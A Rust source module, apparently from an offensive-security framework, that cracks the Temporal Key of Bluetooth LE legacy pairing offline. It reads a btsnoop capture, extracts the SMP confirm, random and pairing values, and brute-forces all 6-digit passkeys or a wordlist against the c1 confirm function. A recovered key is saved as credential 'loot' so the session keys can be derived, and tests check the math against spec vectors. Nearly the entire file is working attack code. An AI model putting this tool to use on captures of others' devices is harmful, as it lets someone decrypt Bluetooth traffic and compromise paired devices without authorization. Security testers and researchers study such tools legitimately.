//! LE legacy pairing TK cracker — offline c1 confirmation attack.

use anyhow::Result;

use crate::module::{ModuleCtx, ModuleOutcome};
use crate::module_info::{ModuleInfo, ModuleRank};

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "LE Legacy Pairing TK Cracker".to_string(),
        description: "Offline dictionary attack on the LE legacy-pairing Temporal Key: parses \
                      a btsnoop capture (setg bt_capture=/path), extracts the SMP Pairing \
                      Confirm/Random + Pres/Preq/address bytes and recomputes the spec \
                      confirm value c1 = e(TK, e(TK, r XOR p1) XOR p2), with p1 = pres||preq||rat||iat \
                      and p2 = 0^32||ia||ra (Core Spec Vol 3 Part H §2.9.2.4), for every candidate \
                      TK (6-digit passkeys by default, wordlist via setg tk_wordlist). Recovered \
                      TKs decrypt the STK → LTK chain. Pure offline crypto — no radio needed."
            .to_string(),
        authors: vec!["rustsploit contributors".to_string()],
        references: vec!["https://www.bluetooth.com/specifications/specs/".to_string()],
        disclosure_date: None,
        rank: ModuleRank::Great,
        default_port: None,
    }
}

#[cfg(all(feature = "bluetooth", target_os = "linux"))]
pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    use crate::bluetooth::btsnoop::{self, SMP_PAIRING_CONFIRM, SMP_PAIRING_RANDOM, SmpPdu};
    use crate::bluetooth::crypto_extra;
    use crate::module::{Finding, FindingKind};

    tracing::trace!("le_legacy_crack capture analysis (target {:?})", ctx.target);

    let mut outcome = ModuleOutcome::ok();

    let path = crate::tenant::resolve()
        .global_options()
        .get("bt_capture")
        .await
        .map(|v| v.trim().to_string())
        .filter(|v| !v.is_empty())
        .ok_or_else(|| anyhow::anyhow!("set bt_capture=/path/to/btsnoop first"))?;

    // Bounded async read: a multi-GB capture must not be slurped
    // synchronously or unboundedly into memory.
    const MAX_CAPTURE_BYTES: usize = 256 * 1024 * 1024;
    let mut capture_file = tokio::fs::File::open(&path)
        .await
        .map_err(|e| anyhow::anyhow!("opening {path}: {e}"))?;
    let capture_meta = capture_file
        .metadata()
        .await
        .map_err(|e| anyhow::anyhow!("stat {path}: {e}"))?;
    let max_capture_u64 = u64::try_from(MAX_CAPTURE_BYTES).unwrap_or(u64::MAX);
    if capture_meta.len() > max_capture_u64 {
        anyhow::bail!(
            "capture {path} is {} bytes, exceeds {} byte cap — refusing unbounded read",
            capture_meta.len(),
            MAX_CAPTURE_BYTES
        );
    }
    let raw = crate::utils::safe_io::read_async_capped(&mut capture_file, MAX_CAPTURE_BYTES)
        .await
        .map_err(|e| anyhow::anyhow!("reading {path}: {e}"))?;
    let records = btsnoop::parse(&raw)?;
    let smp_pdus: Vec<SmpPdu> = btsnoop::extract_smp(&records);
    crate::mprintln!(
        "[*] {path}: {} records, {} SMP PDUs",
        records.len(),
        smp_pdus.len()
    );

    // Every confirm/random pair in the capture, in order. A confirm value is
    // always computed from the random of the SAME side (initiator with
    // initiator, responder with responder), so the cracker tries each
    // (confirm, random) combination rather than assuming which side the
    // parser tagged `sent_by_host` — a passive capture and a controller-side
    // capture both crack. Cross-side combinations simply never match.
    // Wire SMP Confirm/Random payloads are LSO-first; reverse into MSB-first
    // order for `smp_c1`.
    let mut confirms: Vec<[u8; 16]> = Vec::new();
    let mut randoms: Vec<[u8; 16]> = Vec::new();
    for p in &smp_pdus {
        match p.opcode {
            SMP_PAIRING_CONFIRM => {
                if let Some(c) = fixed16_msb(&p.data)
                    && !confirms.contains(&c)
                {
                    confirms.push(c);
                }
            }
            SMP_PAIRING_RANDOM => {
                if let Some(r) = fixed16_msb(&p.data)
                    && !randoms.contains(&r)
                {
                    randoms.push(r);
                }
            }
            _ => {}
        }
    }
    if confirms.is_empty() || randoms.is_empty() {
        anyhow::bail!("capture lacks an SMP Confirm/Random pair — sniff the legacy pairing first");
    }
    for c in &confirms {
        crate::mprintln!("[*] Confirm: {}", crate::bluetooth::hex(c));
    }
    for r in &randoms {
        crate::mprintln!("[*] Random:  {}", crate::bluetooth::hex(r));
    }

    // Pres/Preq from the Pairing Request/Response PDUs (opcodes 0x01/0x02),
    // reconstructed with the opcode byte and reversed into MSB-first order.
    let pres: [u8; 7] = match smp_pdus
        .iter()
        .find(|p| p.opcode == 0x02)
        .and_then(pairing_pdu_msb)
    {
        Some(p) => p,
        None => {
            crate::meprintln!(
                "[!] capture lacks SMP Pairing Response (0x02) — using zero placeholder"
            );
            [0u8; 7]
        }
    };
    let preq: [u8; 7] = match smp_pdus
        .iter()
        .find(|p| p.opcode == 0x01)
        .and_then(pairing_pdu_msb)
    {
        Some(p) => p,
        None => {
            crate::meprintln!(
                "[!] capture lacks SMP Pairing Request (0x01) — using zero placeholder"
            );
            [0u8; 7]
        }
    };

    // Address quadruple is CONSTANT across the capture — extract it once.
    // (The old code re-parsed the whole capture inside the candidate loop,
    // turning a 10^6-candidate run into 10^6 full capture parses.)
    let addr = match btsnoop::extract_smp_addresses(&records) {
        Ok(addr) => Some(addr),
        Err(e) => {
            tracing::debug!(
                "addresses not in capture, using zero placeholders (TK match unlikely): {e:#}"
            );
            None
        }
    };
    let zero_addr = btsnoop::SmpAddresses {
        iat: 0,
        ia: [0u8; 6],
        rat: 0,
        ra: [0u8; 6],
    };
    let addr = addr.as_ref().unwrap_or(&zero_addr);

    // Candidate TK space: all 6-digit passkeys (default) or a wordlist.
    let candidates: Vec<[u8; 16]> = if let Some(wl) = crate::tenant::resolve()
        .global_options()
        .get("tk_wordlist")
        .await
        .map(|v| v.trim().to_string())
        .filter(|v| !v.is_empty())
    {
        const MAX_WORDLIST_BYTES: usize = 64 * 1024 * 1024;
        let mut wl_file = tokio::fs::File::open(&wl)
            .await
            .map_err(|e| anyhow::anyhow!("opening wordlist {wl}: {e}"))?;
        let meta = wl_file
            .metadata()
            .await
            .map_err(|e| anyhow::anyhow!("stat wordlist {wl}: {e}"))?;
        let max_wl_u64 = u64::try_from(MAX_WORDLIST_BYTES).unwrap_or(u64::MAX);
        if meta.len() > max_wl_u64 {
            anyhow::bail!("TK wordlist {wl} exceeds {} byte cap", MAX_WORDLIST_BYTES);
        }
        let raw_bytes = crate::utils::safe_io::read_async_capped(&mut wl_file, MAX_WORDLIST_BYTES)
            .await
            .map_err(|e| anyhow::anyhow!("reading {wl}: {e}"))?;
        let raw = String::from_utf8(raw_bytes)
            .map_err(|e| anyhow::anyhow!("wordlist {wl} is not valid UTF-8: {e}"))?;
        let mut out = Vec::new();
        for line in raw.lines() {
            let entry = line.trim();
            if entry.is_empty() {
                continue;
            }
            match tk_from_wordlist_entry(entry) {
                Some(tk) => out.push(tk),
                None => {
                    crate::meprintln!(
                        "[!] skipping unparseable TK wordlist entry '{}' (want a numeric passkey or 32-char hex TK)",
                        entry
                    );
                }
            }
        }
        out
    } else {
        // Spec §2.9.3.1: TK is the 128-bit big-endian integer whose
        // value is the 6-digit passkey — 12 leading zero octets, then
        // the passkey most-significant octet first.
        (0u32..1_000_000)
            .map(|passkey| u128::from(passkey).to_be_bytes())
            .collect()
    };

    crate::mprintln!("[*] Brute-forcing {} candidate TKs ...", candidates.len());
    let mut found: Option<[u8; 16]> = None;
    for (i, tk) in candidates.iter().enumerate() {
        if i % 100_000 == 0 && i > 0 {
            crate::mprintln!("  [*] {i} candidates tried ...");
            tokio::task::yield_now().await;
        }
        if ctx.is_cancelled() {
            crate::meprintln!("[!] cancelled after {i} candidate TKs.");
            break;
        }
        // First pass: does this TK match any confirm under the captured
        // initiator/responder addresses (or swapped addresses if connection
        // role was unavailable/reversed)?
        let mut matched_confirms: Vec<[u8; 16]> = Vec::new();
        for confirm in &confirms {
            for random in &randoms {
                let as_spec = crypto_extra::smp_c1(
                    tk, random, &pres, &preq, addr.iat, &addr.ia, addr.rat, &addr.ra,
                )?;
                let as_swapped = crypto_extra::smp_c1(
                    tk, random, &pres, &preq, addr.rat, &addr.ra, addr.iat, &addr.ia,
                )?;
                if (computed_matches(as_spec, *confirm) || computed_matches(as_swapped, *confirm))
                    && !matched_confirms.contains(confirm)
                {
                    matched_confirms.push(*confirm);
                }
            }
        }
        if matched_confirms.is_empty() {
            continue;
        }
        // Confirmation re-check: a first-seen single-confirm hit is not
        // enough when the capture carries a second confirm — the correct TK
        // must explain BOTH sides' confirms (under their own orientations).
        // Cross-side false hits die here instead of being reported.
        if confirms.len() >= 2 && matched_confirms.len() < 2 {
            crate::meprintln!(
                "[!] candidate TK matched only {} of {} confirms — treating as unconfirmed cross-side hit, continuing",
                matched_confirms.len(),
                confirms.len()
            );
            continue;
        }
        found = Some(*tk);
        break;
    }

    match found {
        Some(tk) => {
            let hex = crate::bluetooth::hex(&tk);
            crate::mprintln!("[+] TK RECOVERED: {hex}");
            outcome.findings.push(Finding {
                target: path.clone(),
                kind: FindingKind::Credential,
                message: format!("LE legacy TK recovered from {path}: {hex}"),
                data: Some(serde_json::json!({"capture": path, "tk": hex})),
            });
            match crate::loot::store_loot(
                &path,
                "le_tk",
                "LE legacy pairing Temporal Key",
                &tk,
                "creds/bluetooth/le_legacy_crack",
            )
            .await
            {
                Some(id) => crate::mprintln!("[*] TK stored to loot ({id})."),
                None => crate::meprintln!("[!] Failed to persist TK to loot."),
            }
        }
        None => {
            crate::mprintln!("[*] TK not recovered — strong passkey/TK or missing capture fields.")
        }
    }
    Ok(outcome)
}

#[cfg(all(feature = "bluetooth", target_os = "linux"))]
/// True when a computed c1 equals the captured confirm (named so the
/// re-check reads as its own step).
fn computed_matches(computed: [u8; 16], confirm: [u8; 16]) -> bool {
    computed == confirm
}

#[cfg(all(feature = "bluetooth", target_os = "linux"))]
/// Parse one TK wordlist entry into a 16-byte Temporal Key.
///
/// 32-char hex entries (with or without `0x`) decode as raw TK bytes;
/// numeric entries are PASSKEY INTEGERS whose TK is the 128-bit big-endian
/// integer value. Anything else is rejected by the caller.
fn tk_from_wordlist_entry(entry: &str) -> Option<[u8; 16]> {
    let entry = entry.trim();
    let hex_part = entry
        .strip_prefix("0x")
        .or_else(|| entry.strip_prefix("0X"))
        .unwrap_or(entry);
    if hex_part.len() == 32 && hex_part.chars().all(|c| c.is_ascii_hexdigit()) {
        let mut tk = [0u8; 16];
        for (i, slot) in tk.iter_mut().enumerate() {
            let byte_str = hex_part.get(i * 2..i * 2 + 2)?;
            *slot = u8::from_str_radix(byte_str, 16).ok()?;
        }
        return Some(tk);
    }
    match entry.parse::<u128>() {
        Ok(value) => Some(value.to_be_bytes()),
        Err(e) => {
            tracing::trace!(
                "wordlist entry '{entry}' is neither a 32-char hex TK nor a decimal passkey ({e})"
            );
            None
        }
    }
}

#[cfg(all(feature = "bluetooth", target_os = "linux"))]
/// Extract a 16-byte Confirm/Random value from on-air LSO-first SMP PDU
/// payload bytes and reverse into MSB-first order expected by `smp_c1`.
fn fixed16_msb(data: &[u8]) -> Option<[u8; 16]> {
    let mut out = [0u8; 16];
    out.copy_from_slice(data.get(..16)?);
    out.reverse();
    Some(out)
}

#[cfg(all(feature = "bluetooth", target_os = "linux"))]
/// Reconstruct the 7-octet `preq`/`pres` array expected by `smp_c1` from a
/// decoded `SmpPdu` (whose `opcode` was split from the 6 parameter octets).
/// Wire octets are LSO-first, while `c1` packs `[d5, d4, d3, d2, d1, d0, opcode]`.
fn pairing_pdu_msb(pdu: &crate::bluetooth::btsnoop::SmpPdu) -> Option<[u8; 7]> {
    let d = pdu.data.get(..6)?;
    Some([
        *d.get(5)?,
        *d.get(4)?,
        *d.get(3)?,
        *d.get(2)?,
        *d.get(1)?,
        *d.first()?,
        pdu.opcode,
    ])
}

#[cfg(not(all(feature = "bluetooth", target_os = "linux")))]
pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    tracing::trace!(
        "le_legacy_crack unavailable without bluetooth feature (target {:?})",
        ctx.target
    );
    anyhow::bail!(
        "le_legacy_crack requires the `bluetooth` feature (btsnoop capture analysis via setg bt_capture)."
    )
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "bluetooth/le_legacy_crack",
    native,
    local
);

#[cfg(all(test, feature = "bluetooth", target_os = "linux"))]
mod tests {
    use super::{fixed16_msb, pairing_pdu_msb, tk_from_wordlist_entry};
    use crate::bluetooth::btsnoop::SmpPdu;
    use crate::bluetooth::crypto_extra::smp_c1;

    #[test]
    fn numeric_passkey_becomes_integer_tk() {
        let tk = tk_from_wordlist_entry("123456").expect("numeric TK"); // audit-allow: test
        assert_eq!(tk.get(12..16), Some([0x00, 0x01, 0xe2, 0x40].as_slice())); // audit-allow: test
        assert!(tk.get(..12).is_some_and(|p| p.iter().all(|b| *b == 0))); // audit-allow: test
    }

    #[test]
    fn hex_tk_decodes_and_junk_rejected() {
        let tk = tk_from_wordlist_entry("00112233445566778899aabbccddeeff").expect("hex TK"); // audit-allow: test
        assert_eq!(tk.first().copied(), Some(0x00)); // audit-allow: test
        assert_eq!(tk.get(15).copied(), Some(0xff)); // audit-allow: test
        let dec_hex = tk_from_wordlist_entry("00000000000000000000000000000010").expect("hex TK"); // audit-allow: test
        assert_eq!(dec_hex.get(15).copied(), Some(0x10)); // audit-allow: test
        assert_eq!(tk_from_wordlist_entry("not-a-tk!!"), None); // audit-allow: test
        assert_eq!(tk_from_wordlist_entry(""), None); // audit-allow: test
    }

    #[test]
    fn wire_smp_pdus_match_core_spec_c1_vector() {
        // Core Spec Vol 3 Part H Appendix D.2 wire-order PDUs (LSO-first):
        // Pairing Request:  01 01 00 00 10 07 07
        // Pairing Response: 02 03 00 00 08 00 05
        let preq_pdu = SmpPdu {
            sent_by_host: true,
            opcode: 0x01,
            data: vec![0x01, 0x00, 0x00, 0x10, 0x07, 0x07],
        };
        let pres_pdu = SmpPdu {
            sent_by_host: false,
            opcode: 0x02,
            data: vec![0x03, 0x00, 0x00, 0x08, 0x00, 0x05],
        };
        let preq = pairing_pdu_msb(&preq_pdu).expect("preq"); // audit-allow: test
        let pres = pairing_pdu_msb(&pres_pdu).expect("pres"); // audit-allow: test
        let r_wire = [
            0xe0, 0x2e, 0x70, 0xc6, 0x4e, 0x27, 0x88, 0x63, 0x0e, 0x6f, 0xad, 0x56, 0x21, 0xd5,
            0x83, 0x57,
        ];
        let c_wire = [
            0x86, 0x3b, 0xf1, 0xbe, 0xc5, 0x4d, 0xa7, 0xd2, 0xea, 0x88, 0x89, 0x87, 0xef, 0x3f,
            0x1e, 0x1e,
        ];
        let r = fixed16_msb(&r_wire).expect("random"); // audit-allow: test
        let c = fixed16_msb(&c_wire).expect("confirm"); // audit-allow: test
        let ia = [0xa1, 0xa2, 0xa3, 0xa4, 0xa5, 0xa6];
        let ra = [0xb1, 0xb2, 0xb3, 0xb4, 0xb5, 0xb6];
        let computed = smp_c1(&[0u8; 16], &r, &pres, &preq, 1, &ia, 0, &ra).expect("c1"); // audit-allow: test
        assert_eq!(computed, c); // audit-allow: test
    }
}
